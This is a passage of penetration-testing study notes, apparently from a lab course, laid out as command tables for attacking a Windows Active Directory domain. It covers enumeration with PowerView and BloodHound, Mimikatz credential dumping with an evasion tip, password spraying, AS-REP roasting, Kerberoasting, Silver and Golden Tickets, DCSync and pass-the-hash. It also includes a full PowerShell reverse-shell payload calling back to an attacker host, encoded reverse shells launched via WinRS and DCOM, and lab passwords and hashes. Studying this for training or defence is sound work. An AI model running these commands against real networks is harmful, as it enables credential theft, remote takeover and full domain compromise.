|  6   | **CLIENT75** | `Get-NetGroup \| select cn` | "List of all groups" |
|  7   | **CLIENT75** | `Get-NetComputer \| select operatingsystem,dnshostname` | "See what computers are on the network and what Windows they have" |
|  8   | **CLIENT75** | `Find-LocalAdminAccess` | "Look to see which computers I am admin on" → **You can pivot!** |

---

### 8.20.4 Mode 4: I want to see who is online → Session Enumeration

**Simple story:** Finding logged in users = finding targets for credential theft!

| Step | Where to run it? | Order                                           | Simple reason (how)                                |
| :--: | -------------- | ----------------------------------------------- | ------------------------------------------------- |
|  1   | **CLIENT75**   | `Get-NetSession -ComputerName files04`          | "See who is logged on to the file server"                    |
|  2   | **CLIENT75**   | `Get-NetSession -ComputerName files04 -Verbose` | "If it makes an error, see what happened"                        |
|  3   | **CLIENT75**   | `cd C:\Tools\PSTools`                           | "Go to PsLoggedOn Tool"                       |
|  4   | **CLIENT75**   | `.\PsLoggedon.exe \\files04`                    | "See who is logged in with the registry" → for example, jeff is logged in! |
|  5   | **CLIENT75**   | `.\PsLoggedon.exe \\client74`                   | "Let's see who is on the client 74" → for example, jeffadmin!   |

---

### 8.20.5 Mode 5: I want to see the services → SPN Enumeration

**Simple story:** Services (such as IIS, SQL) have their own user. If we catch that user, we have access to the service and data!

| Step | Where to run it? | Order                                                            | Simple reason (how)                        |
| :--: | -------------- | ---------------------------------------------------------------- | ----------------------------------------- |
|  1   | **CLIENT75**   | `setspn -L iis_service`                                          | "See what server this web service user is connected to" |
|  2   | **CLIENT75**   | `Get-NetUser -SPN \| select samaccountname,serviceprincipalname` | "Find all users of the service"            |
|  3   | **CLIENT75**   | `nslookup.exe web04.corp.com`                                    | "See where this web server is" → Gives the IP!   |

---

### 8.20.6 Mode 6: I want to see the permissions → ACL Enumeration

**Simple story:** Maybe we have permission on another user or group that we don't know! For example, maybe we can add ourselves to the management group!

| Step | Where to run it? | Order                                                                                                                                                 | Simple reason (how)                                             |
| :--: | -------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------- |
|  1   | **CLIENT75**   | `Get-ObjectAcl -Identity stephanie`                                                                                                                   | "See what permissions have been set on me"                         |
|  2   | **CLIENT75**   | `Get-ObjectAcl -Identity "Management Department" \| ? {$_.ActiveDirectoryRights -eq "GenericAll"} \| select SecurityIdentifier,ActiveDirectoryRights` | "See who has full access to the Management group"                |
|  3   | **CLIENT75**   | `Convert-SidToName S-1-5-21-...`                                                                                                                      | "Convert this password to a real name" → for example, CORP\stephanie! |
|  4   | **CLIENT75**   | `net group "Management Department" stephanie /add /domain`                                                                                            | "Add me to the Management group!"                         |
|  5   | **CLIENT75**   | `Get-NetGroup "Management Department" \| select member`                                                                                               | "Check to see if I am added or not"                                  |

---

### 8.20.7 Mode 7: I want to see shared files → Share Enumeration

**Simple story:** There may be passwords, emails, or sensitive files in shares!

| Step | Where to run it? | Order                                                                         | Simple reason (how)                                        |
| :--: | -------------- | ----------------------------------------------------------------------------- | --------------------------------------------------------- |
|  1   | **CLIENT75**   | `Find-DomainShare`                                                            | "Find all shared folders"                         |
|  2   | **CLIENT75**   | `ls \\dc1.corp.com\sysvol\corp.com\`                                          | "Go to SYSVOL and see what's going on"                             |
|  3   | **CLIENT75**   | `cat \\dc1.corp.com\sysvol\corp.com\Policies\oldpolicy\old-policy-backup.xml` | "Open this XML file" → The password may be encrypted! |
|  4   | **Kali**       | `gpp-decrypt "+bsY0V3d4/KgX3VJdO/vyepPfAN1zMFTiQDApgR92JE"`                   | "Break the encrypted password!"                             |

---

### 8.20.8 Mode 8: I want to see everything → BloodHound (automatic!)

**Simple story:** Are you tired of searching? Let a tool pull everything out and draw a plan!

| Step | Where to run it? | Order                                                                                                             | Simple reason (how)                                         |
| :--: | -------------- | ----------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------- |
|  1   | **Kali**       | `sudo neo4j start`                                                                                                | "Turn on the graphic database"                                 |
|  2   | **Kali**       | `bloodhound`                                                                                                      | "Open BloodHound"                                     |
|  3   | **CLIENT75**   | `powershell -ep bypass`                                                                                           | "Prepare PowerShell"                                   |
|  4   | **CLIENT75**   | `Import-Module .\Sharphound.ps1`                                                                                  | "Load SharpHound"                                |
|  5   | **CLIENT75**   | `Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Users\stephanie\Desktop\ -OutputPrefix "corp audit"` | "Go collect all the domain information and put it in a ZIP file" |
|  6   | **Kali**       | (Take the ZIP file from CLIENT75 to Kali)                                                                            | "Take the data file for analysis"                           |
|  7   | **Kali**       | (In BloodHound: Upload Data → choose ZIP file)                                                             | "Upload data to BloodHound"                    |
|  8   | **Kali**       | (In BloodHound: Analysis → Find Shortest Paths to Domain Admins)                                                 | "Tell me what the shortest way to reach the domain admin is!"  |

---

## 8.21 The final cheat sheet

| If ...                     | What does it mean?                   | Go to             | Key command                                                             |
| -------------------------- | ------------------------- | -------------------- | ----------------------------------------------------------------------- |
| You just arrived              | you don't know anything             | **net.exe**          | `net user /domain`                                                      |
| net.exe is missing            | It does not see nested groups | **PowerShell .NET**  | `[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()` |
| You want to be fast          | You want a ready tool       | **PowerView**        | `Import-Module .\PowerView.ps1`                                         |
| Want to see who is online?   | for credential theft      | **PsLoggedOn**       | `.\PsLoggedon.exe \\files04`                                            |
| Do you want to see the services?  | SQL, IIS, Exchange        | **setspn**           | `setspn -L iis_service`                                                 |
| Do you think you have permission? | But you are not sure           | **Get-ObjectAcl**    | `Get-ObjectAcl -Identity "Management Department"`                       |
| Do you want to search a file?         | Maybe you will find the password       | **Find-DomainShare** | `Find-DomainShare`                                                      |
| You want to see everything    | Full domain map           | **BloodHound**       | `Invoke-BloodHound -CollectionMethod All`                               |

---

Which part should I explain more?




## 8.22 Attacking Active Directory Authentication



### 8.22.1 NTLM Authentication
**Scenario:** NTLM authentication protocol theoretical explanation - no practical instructions


#### 8.22.1.1 Kerberos Authentication
**Scenario:** Theoretical explanation of the Kerberos authentication protocol - no practical command

| Type of attack        | NTLM | Kerberos       |
| --------------- | ---- | -------------- |
| Pass-the-Hash   | ✅    | ❌              |
| NTLM Relay      | ✅    | ❌              |
| Hash Cracking   | ✅    | ⚠️ (not directly) |
| Kerberoasting   | ❌    | ✅              |
| AS-REP Roasting | ❌    | ✅              |
| Pass-the-Ticket | ❌    | ✅              |
| Golden Ticket   | ❌    | ✅              |
| Silver Ticket   | ❌    | ✅              |

| If you steal this | Result                                      |
| -------------- | ------------------------------------------ |
| NTLM Hash      | Login without password                        |
| TGT            | Access to services                         |
| Service Ticket | Ability to crack password                       |
| krbtgt hash    | Creating Golden Ticket (full domain access 😈) |

| Show                | Result           |
| -------------------- | --------------- |
| Connect with IP          | NTLM            |
| hostname inside the domain | Kerberos        |
| SPN exists        | Kerberos target |
| SMB / legacy app     | Usually NTLM    |

| If you see       | Go to         |
| -------------- | --------------- |
| You got hash     | Pass-the-Hash   |
| Did you see SPN?       | Kerberoasting   |
| pre-auth off | AS-REP roast    |
| You got a ticket   | Pass-the-Ticket |
| krbtgt hash    | Golden Ticket   |
NTLM → hash attack
Kerberos → ticket attack

---

#### 8.22.1.2 Cached AD Credentials

**Scenario:** Extracting NTLM hashes and Kerberos tickets from LSASS memory with Mimikatz on CLIENT75 machine

| Command                                                                                | Machine/server                     | Description                                              |
| -------------------------------------------------------------------------------------- | ------------------------------ | ---------------------------------------------------- |
| `xfreerdp /cert-ignore /u:jeff /d:corp.com /p:HenchmanPutridBonbon11 /v:10.10.10.10` | Kali                           | RDP connection to CLIENT75 with user jeff for initial access |
| `cd C:\Tools`                                                                          | CLIENT75 (Windows)             | Go to the Tools folder                                 |
| `.\mimikatz.exe`                                                                       | CLIENT75 (Windows)             | Mimikatz performance                                       |
| `privilege::debug`                                                                     | CLIENT75 (Windows on Mimikatz) | Privilege activation required to access LSASS        |
| `sekurlsa::logonpasswords`                                                             | CLIENT75 (Windows on Mimikatz) | Extracting NTLM hashes of logged in users                |
| `dir \\web04.corp.com\backup`                                                          | CLIENT75 (Windows PowerShell)  | Access to SMB share to create service ticket            |
| `sekurlsa::tickets`                                                                    | CLIENT75 (Windows on Mimikatz) | Display cached Kerberos tickets in memory              |

	 NTLM     : 2688c6d2af5e9c7ddb268899123744ea
	 SHA1     : f57d987a25f39a2887d158e8d5ac41bc8971352f

**Important note:** Mimikatz is a powerful tool for extracting credentials from LSASS. For evasion, you can use methods such as running from memory with PowerShell or dumping LSASS with Task Manager.

---



#### 8.22.1.3 Password Attacks

**Scenario:** Conducting Password Spraying attacks with three different methods (LDAP, SMB, Kerberos) to find valid credentials

**Problem:** The need to identify valid passwords for domain users without locking out accounts

**Solution:** Checking account lock policy and using three password spraying techniques

| Command                                                                                        | Machine/server                    | Description                                                       |
| ---------------------------------------------------------------------------------------------- | ----------------------------- | ------------------------------------------------------------- |
| `net accounts`                                                                                 | CLIENT75 (Windows PowerShell) | Display domain account policy (lockout threshold and duration)       |
| `$domainObj = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()`           | CLIENT75 (Windows PowerShell) | Get current domain information                                     |
| `$PDC = ($domainObj.PdcRoleOwner).Name`                                                        | CLIENT75 (Windows PowerShell) | Find the name of PDC (Primary Domain Controller)                     |
| `$SearchString = "LDAP://"`                                                                    | CLIENT75 (Windows PowerShell) | Start building the LDAP search string                                    |
| `$SearchString += $PDC + "/"`                                                                  | CLIENT75 (Windows PowerShell) | Add the PDC name to the LDAP string                               |
| `$DistinguishedName = "DC=$($domainObj.Name.Replace('.', ',DC='))"`                            | CLIENT75 (Windows PowerShell) | Construct DN from domain name                                          |
| `$SearchString += $DistinguishedName`                                                          | CLIENT75 (Windows PowerShell) | Completing the LDAP search string                                        |
| `New-Object System.DirectoryServices.DirectoryEntry($SearchString, "pete", "$PASS")`       | CLIENT75 (Windows PowerShell) | LDAP authentication test with specified credentials                        |
| `powershell -ep bypass`                                                                        | CLIENT75 (Windows PowerShell) | Run PowerShell with bypass execution policy                   |
| `.\Spray-Passwords.ps1 -Pass $PASS -Admin`<br><br>C:\Tools\Spray-Passwords.ps1             | CLIENT75 (Windows PowerShell) | Running the password spraying script on admin accounts           |
| `cat users.txt`                                                                                | Kali                          | Display the contents of the user list file                                |
| `crackmapexec smb 10.10.10.10 -u users.txt -p '$PASS' -d corp.com --continue-on-success` | Kali                          | Password spraying via SMB with crackmapexec                 |
| `crackmapexec smb 10.10.10.10 -u user -p 'Flowers1' -d corp.com`                             | Kali                          | Single credential test with crackmapexec to check admin access |
| `type .\usernames.txt`                                                                         | CLIENT75 (Windows PowerShell) | Show username list                                         |
| `.\kerbrute_windows_amd64.exe passwordspray -d corp.com .\usernames.txt "$PASS"`           | CLIENT75 (Windows)            | Password spraying through Kerberos with kerbrute                |

	Lockout threshold:                                    5
	Lockout duration (minutes):                           30
	Lockout observation window (minutes):                 30

**spray-password.ps1**
**# Kerbrute**
---

#### 8.22.1.4 AS-REP Roasting

**Scenario:** Extracting and cracking AS-REP hash from users who have disabled preauthentication (user)

**Problem:** Finding users with "Do not require Kerberos preauthentication" setting and extracting a crackable hash

**Solution:** Use GetNPUsers and Rubeus to get AS-REP hash and crack with Hashcat

| Command                                                                                                                        | Machine/server                    | Description                                                 |
| ------------------------------------------------------------------------------------------------------------------------------ | ----------------------------- | ------------------------------------------------------- |
| `impacket-GetNPUsers -dc-ip 10.10.10.10 -request -outputfile hashes.asreproast corp.com/pete`<br>                            | Kali                          | Identify users vulnerable to AS-REP Roasting and hash storage |
| `hashcat --help \| grep -i "Kerberos"`<br><br>18200 \| Kerberos 5, etype 23, AS-REP                        \| Network Protocol | Kali                          | Finding the correct Hashcat mode to crack the Kerberos hash            |
| `sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force`     | Kali                          | AS-REP hash crack with Hashcat mode 18200                     |
| `cd C:\Tools`                                                                                                                  | CLIENT75 (Windows PowerShell) | Go to the Tools folder                                    |
| `.\Rubeus.exe asreproast /nowrap`                                                                                              | CLIENT75 (Windows)            | AS-REP hash extraction with Rubeus on Windows                  |
| `sudo hashcat -m 18200 hashes.asreproast2 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force`    | Kali                          | AS-REP hash crack extracted with Rubeus                     |
**GetNPUsers**
**Rubeus**
**Additional note - Targeted AS-REP Roasting:**

| Command                                             | Machine/server                                 | Description                                    |
| --------------------------------------------------- | ------------------------------------------ | ------------------------------------------ |
| `Get-DomainUser -PreauthNotRequired`                | CLIENT75 (Windows PowerShell with PowerView) | Identify users with disabled preauth         |
| `impacket-GetNPUsers corp.com/pete` (without -request) | Kali                                       | Identify vulnerable users without requesting a TGT |
corp.com/pete :
Get-ADUser -Filter *
Get-NetUser

---

#### 8.22.1.5 Kerberoasting

**Scenario:** TGS-REP hash extraction and cracking from registered SPNs for domain users (iis_service)

**Problem:** Accessing services that run with a service account with a weak password

**Solution:** Request a service ticket (TGS) and crack the hash to get the plaintext password.

| Command                                                                                                                        | Machine/server         | Description                               |
| ------------------------------------------------------------------------------------------------------------------------------ | ------------------ | ------------------------------------- |
| `.\Rubeus.exe kerberoast /outfile:hashes.kerberoast`                                                                           | CLIENT75 (Windows) | Extracting TGS-REP hashes from SPNs with Rubeus |
| `cat hashes.kerberoast`                                                                                                        | Kali               | Display the extracted hash                  |
| `hashcat --help \| grep -i "Kerberos"`<br><br>13100 \| Kerberos 5, etype 23, TGS-REP                       \| Network Protocol | Kali               | Find the correct Hashcat mode for TGS-REP  |
| `sudo hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force`     | Kali               | TGS-REP hash crack with Hashcat mode 13100  |
| `sudo impacket-GetUserSPNs -request -dc-ip 10.10.10.10 corp.com/pete`                                                        | Kali               | Extracting TGS-REP from Linux with impacket |
| `sudo hashcat -m 13100 hashes.kerberoast2 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force`    | Kali               | TGS-REP hash crack extracted from Linux  |

**Additional note - Targeted Kerberoasting:**

| Command                                                                                 | Machine/server                                 | Description                                         |
| --------------------------------------------------------------------------------------- | ------------------------------------------ | ----------------------------------------------- |
| `Set-DomainObject -Identity targetuser -Set @{serviceprincipalname='nonexistent/BLAH'}` | CLIENT75 (Windows PowerShell with PowerView) | Setting fake SPN for target user for Kerberoasting |

---

#### 8.22.1.6 Silver Tickets

**Scenario:** Forging service ticket (Silver Ticket) using SPN hash for unauthorized access to HTTP service

**Problem:** Unable to access the IIS service on WEB04 with the current user (jeff)

**Solution:** extracting the iis_service hash from LSASS, forging a Silver Ticket and injecting it for high privilege access

| Command                                                                                                                                                                           | Machine/server                     | Description                                                    |
| --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------ | ---------------------------------------------------------- |
| `iwr -UseDefaultCredentials http://web04`                                                                                                                                         | CLIENT75 (Windows PowerShell)  | Test access to the web server with the current credential (must fail)   |
| `privilege::debug`                                                                                                                                                                | CLIENT75 (Windows on Mimikatz) | Privilege activation required                                   |
| `sekurlsa::logonpasswords`                                                                                                                                                        | CLIENT75 (Windows on Mimikatz) | Extract the NTLM hash of the iis_service account                          |
| `whoami /user`                                                                                                                                                                    | CLIENT75 (Windows PowerShell)  | Get domain SID from current user exit                       |
| `kerberos::golden /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX /domain:corp.com /ptt /target:web04.corp.com /service:http /rc4:4d28cf5252d39971419580a51484ca09 /user:jeffadmin` | CLIENT75 (Windows on Mimikatz) | Forge and inject Silver Ticket to access HTTP SPN         |
| `klist`                                                                                                                                                                           | CLIENT75 (Windows PowerShell)  | Check cached Kerberos tickets to ensure successful inject |
| `iwr -UseDefaultCredentials http://web04`                                                                                                                                         | CLIENT75 (Windows PowerShell)  | Re-access the web server with Silver Ticket (must succeed)    |

---

#### 8.22.1.7 Domain Controller Synchronization

**Scenario:** Perform a DCSync attack to extract the NTLM hash of each domain user by impersonating the Domain Controller

**Problem:** Need to access credentials of all domain users without direct access to DC

**Solution:** Use replication rights to request hashes from DC with Mimikatz and secretsdump

> [!hint]
> ```powershell
> Get-DomainObjectAcl -Identity "DC=corp,DC=com" -ResolveGUIDs |
> ? { $_.ActiveDirectoryRights -match "Replicating Directory Changes" }
> ```
> Replicating Directory Changes
> Replicating Directory Changes All
> ```powershell
> whoami /all
> ```
> - Domain Admins
> - Enterprise Admins
> ```powershell
> Get-NetUser -UserName jeffadmin | select memberof
> ```
> Domain Admins
>

| Command                                                                                                          | Machine/server                     | Description                                        |
| ---------------------------------------------------------------------------------------------------------------- | ------------------------------ | ---------------------------------------------- |
| `cd C:\Tools\`<br>`.\mimikatz.exe`<br>`lsadump::dcsync /user:corp\user`                                          | CLIENT75 (Windows on Mimikatz) | Extracting user's NTLM hash with impersonate DC   |
| `hashcat -m 1000 hashes.dcsync /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force` | Kali                           | Extracted NTLM hash crack                        |
| `lsadump::dcsync /user:corp\Administrator`                                                                       | CLIENT75 (Windows on Mimikatz) | Domain Administrator hash extraction                |
| `impacket-secretsdump -just-dc-user user corp.com/jeffadmin:"BrouhahaTungPerorateBroom2023\!"@10.10.10.10`     | Kali                           | Doing DCSync from Linux with impacket-secretsdump |

|Tools|Source of information|Need access|Range|Main application|
|---|---|---|---|---|
|`sekurlsa::logonpasswords`|RAM memory (LSASS)|SYSTEM on a machine|Just the same system|Extracting password/hash of logged in users|
|`lsadump::dcsync`|Active Directory (DC replication)|Replication rights / Domain Admin|The entire domain|Getting each user's hash from DC (like admin and krbtgt)|
LSASS = memory of a computer
DCSync = the brain of the entire network (Active Directory)

---


## 8.23 Analysis of Lateral Movement scenarios in Active Directory



### 8.23.1 General scenario
The intruder, with access to jeff on CLIENT74, intends to infiltrate FILES04 (10.10.10.10) using the credentials of jen (domain user and member of Local Administrators) and execute a reverse shell.

#### 8.23.1.1 Table of commands

| Command                                                                                                                                                                                                                                                                            | Machine/server                                                                                                                                                                                                                                                                                                                                                                                | Purpose and description                                                                |                                        |
| ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------- | -------------------------------------- |
| `wmic /node:10.10.10.10 /user:jen /password:$PASS process call create "calc"`                                                                                                                                                                                                | CLIENT74 (as jeff)                                                                                                                                                                                                                                                                                                                                                                  | Initial test of remote process execution on FILES04 via WMI to create Calculator |                                        |
| `$username = 'jen';`                                                                                                                                                                                                                                                               | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Defining the username variable to create the PSCredential object                         |                                        |
| `$password = '$PASS';`                                                                                                                                                                                                                                                         | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Define the password variable                                                         |                                        |
| `$secureString = ConvertTo-SecureString $password -AsPlaintext -Force;`                                                                                                                                                                                                            | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Convert password to SecureString for secure use                              |                                        |
| `$credential = New-Object System.Management.Automation.PSCredential $username, $secureString;`                                                                                                                                                                                     | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Create PSCredential object for authentication                                     |                                        |
| `$options = New-CimSessionOption -Protocol DCOM`                                                                                                                                                                                                                                   | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Setting DCOM protocol for CIM session                                           |                                        |
| `$session = New-Cimsession -ComputerName 10.10.10.10 -Credential $credential -SessionOption $Options`                                                                                                                                                                            | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Create CIM session to FILES04                                                 |                                        |
| `$command = 'calc';`                                                                                                                                                                                                                                                               | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Definition of payload (Calculator)                                                   |                                        |
| `Invoke-CimMethod -CimSession $Session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine =$Command};`                                                                                                                                                           | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Execute remote process on FILES04 via WMI                                 |                                        |
| `import sys`                                                                                                                                                                                                                                                                       | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                           | import sys library for Python scripts                                      |                                        |
| `import base64`                                                                                                                                                                                                                                                                    | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                           | import base64 library for encoding                                         |                                        |
| `payload = '$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535                                                                                                                                         | %{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 \| Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'` | Kali (attacker)                                                              | PowerShell reverse shell payload definition |
| `cmd = "powershell -nop -w hidden -e " + base64.b64encode(payload.encode('utf16')[2:]).decode()`                                                                                                                                                                                   | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                           | Building a PowerShell command with a base64-encoded payload                              |                                        |
| `print(cmd)`                                                                                                                                                                                                                                                                       | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                           | Print the final order                                                              |                                        |
| `python3 encode.py`                                                                                                                                                                                                                                                                | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                           | Run the encoding script                                                       |                                        |
| `nc -lnvp 443`                                                                                                                                                                                                                                                                     | Kali (attacker)                                                                                                                                                                                                                                                                                                                                                                           | Setting up Netcat listener to receive reverse shell                         |                                        |
| `$Command = 'powershell -nop -w hidden -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5AD...HUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA';`                          | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Base64-encoded reverse shell payload definition                                   |                                        |
| `winrs -r:files04 -u:jen -p:$PASS "cmd /c hostname & whoami"`                                                                                                                                                                                                                  | CLIENT74 (as jeff)                                                                                                                                                                                                                                                                                                                                                                  | Testing remote command execution on FILES04 via WinRS                            |                                        |
| `winrs -r:files04 -u:jen -p:$PASS "powershell -nop -w hidden -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5AD...HUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA"` | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Running reverse shell through WinRS on FILES04                                |                                        |
| `New-PSSession -ComputerName 10.10.10.10 -Credential $credential`                                                                                                                                                                                                                | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Create PowerShell remoting session to FILES04                                 |                                        |
| `Enter-PSSession 1`                                                                                                                                                                                                                                                                | CLIENT74                                                                                                                                                                                                                                                                                                                                                                                  | Login to session ID 1 to interact with FILES04                                   |                                        |

---



#### 8.23.1.2 General scenario
With corp (local administrator) access on CLIENT74, the intruder plans to infiltrate FILES04 using PsExec and jen's credentials and obtain an interactive shell.

#### 8.23.1.3 Table of commands (continued)

| Order | Machine/server | Purpose and description |
|-------|-----------|---------------|
| `.\PsExec64.exe -i \\FILES04 -u corp\jen -p $PASS cmd` | CLIENT74 (as corp) | Running interactive command shell on FILES04 using PsExec and jen credentials |

---



#### 8.23.1.4 General scenario (continued)
The intruder from Kali plans to break into FILES04 using the NTLM hash of the Administrator user (which he already obtained) without requiring a plaintext password.

#### 8.23.1.5 Table of commands (continued)

| Order | Machine/server | Purpose and description |
|-------|-----------|---------------|
| `/usr/bin/impacket-wmiexec -hashes :2892D26CDF84D7A70E2EB3B9F05C425E Administrator@10.10.10.10` | Kali (attacker) | Run Pass-the-Hash using impacket-wmiexec to access FILES04 with NTLM hash Administrator |

---



#### 8.23.1.6 General scenario (continued)
With jeff's access on CLIENT76, the intruder first caches jen's credentials, then uses Mimikatz to convert jen's NTLM hash to a Kerberos TGT, and finally hacks FILES04 with PsExec.

#### 8.23.1.7 Table of commands (continued)

| Order | Machine/server | Purpose and description |
|-------|-----------|---------------|
| `privilege::debug` | CLIENT76 (on Mimikatz) | Enable debug privilege to access LSASS |
| `sekurlsa::logonpasswords` | CLIENT76 (on Mimikatz) | Dump cached credentials and NTLM hash of users |
| `sekurlsa::pth /user:jen /domain:corp.com /ntlm:369def79d8372408bf6e93364cc93075 /run:powershell` | CLIENT76 (on Mimikatz) | Create new PowerShell process with NTLM hash jen (Overpass the Hash) |
| `klist` | CLIENT76 (new in PowerShell) | Show Kerberos tickets cache (empty at first) |
| `net use \\files04` | CLIENT76 (new in PowerShell) | Authenticate to FILES04 to receive TGT and TGS |
| `klist` | CLIENT76 (new in PowerShell) | Show Kerberos tickets (TGT and TGS for CIFS) |
| `cd C:\tools\SysinternalsSuite\` | CLIENT76 | Change path to PsExec folder |
| `.\PsExec.exe \\files04 cmd` | CLIENT76 | Run remote command shell on FILES04 using Kerberos authentication |

---



#### 8.23.1.8 General scenario (continued)
With jen access on CLIENT76, the intruder intends to access the backup folder on WEB04, which only the user has access to. He exports TGS Dow and injects it in his session.

#### 8.23.1.9 Table of commands (continued)

| Order | Machine/server | Purpose and description |
|-------|-----------|---------------|
| `whoami` | CLIENT76 (as jen) | Current authentication (corp\jen) |
| `ls \\web04\backup` | CLIENT76 | Shared folder access test (Access Denied) |
| `privilege::debug` | CLIENT76 (on Mimikatz) | Enable debug privilege |
| `sekurlsa::tickets /export` | CLIENT76 (on Mimikatz) | Export all TGT/TGS from memory to .kirbi files |
| `dir *.kirbi` | CLIENT76 | Display the exported ticket files |
| `kerberos::ptt [0;12bd0]-0-0-40810000-user@cifs-web04.kirbi` | CLIENT76 (on Mimikatz) | Inject TGS Dove for CIFS/web04 into the current session |
| `klist` | CLIENT76 | Confirmation of ticket injection (display of Dow ticket) |
| `ls \\web04\backup` | CLIENT76 | Successful access to shared folder using Dou ticket |

---



#### 8.23.1.10 General scenario (continued)
With jen access on CLIENT74, the intruder plans to infiltrate FILES04 using DCOM and MMC Application Object and execute reverse shell.

#### 8.23.1.11 Table of commands (continued)

| Order | Machine/server | Purpose and description |
|-------|-----------|---------------|
| `$dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","10.10.10.10"))` | CLIENT74 (as jen) | Create remote instance of MMC Application on FILES04 |
| `$dcom.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c calc","7")` | CLIENT74 | Running Calculator on FILES04 through DCOM |
| `tasklist \| findstr "calc"` | FILES04 | Confirm the implementation of Calculator (win32calc.exe) |
| `$dcom.Document.ActiveView.ExecuteShellCommand("powershell",$null,"powershell -nop -w hidden -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5A...AC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA","7")` | CLIENT74 | Running base64-encoded reverse shell on FILES04 via DCOM |
| `nc -lnvp 443` | Kali (attacker) | Setting up listener to receive reverse shell |

---



#### 8.23.1.12 General scenario (continued)
The intruder first accesses DC1 as jeffadmin, dumps the krbtgt hash, then creates a Golden Ticket from CLIENT74 for jen, who has Domain Admin rights, and finally infiltrates DC1 with PsExec.

#### 8.23.1.13 Table of commands (continued)

| Order | Machine/server | Purpose and description |
|-------|-----------|---------------|
| `PsExec64.exe \\DC1 cmd.exe` | CLIENT74 (as jen) | Initial test of access to DC1 (Access Denied) |
| `privilege::debug` | DC1 (as jeffadmin, on Mimikatz) | Enable debug privilege |
| `lsadump::lsa /patch` | DC1 (on Mimikatz) | Dump password hashes including krbtgt |
| `kerberos::purge` | CLIENT74 (as jen, on Mimikatz) | Delete existing tickets |
| `whoami /user` | CLIENT76 | Get domain SID (S-1-5-21-XXXXXXXXX-XXXXXXXXX-XXXXXXXXX) |
| `kerberos::golden /user:jen /domain:corp.com /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX /krbtgt:1693c6cefafffc7af11ef34d1c788f47 /ptt` | CLIENT74 (on Mimikatz) | Create and inject Golden Ticket for jen with Domain Admin rights |
| `misc::cmd` | CLIENT74 (on Mimikatz) | Patching cmd.exe to use ticket |
| `PsExec.exe \\dc1 cmd.exe` | CLIENT74 | Successful access to DC1 with Golden Ticket |
| `whoami /groups` | DC1 | Confirmation of membership in Domain Admins and other privileged groups |
| `psexec.exe \\10.10.10.10 cmd.exe` | CLIENT74 | Access Test with IP (NTLM) - Access Denied |

---



#### 8.23.1.14 General scenario (continued)
With jeffadmin access on DC1, the intruder makes a shadow copy of C: drive using vshadow, extracts the ntds.dit file and SYSTEM hive, and on Kali extracts all domain credentials with secretsdump.

#### 8.23.1.15 Table of commands (continued)

| Order | Machine/server | Purpose and description |
|-------|-----------|---------------|
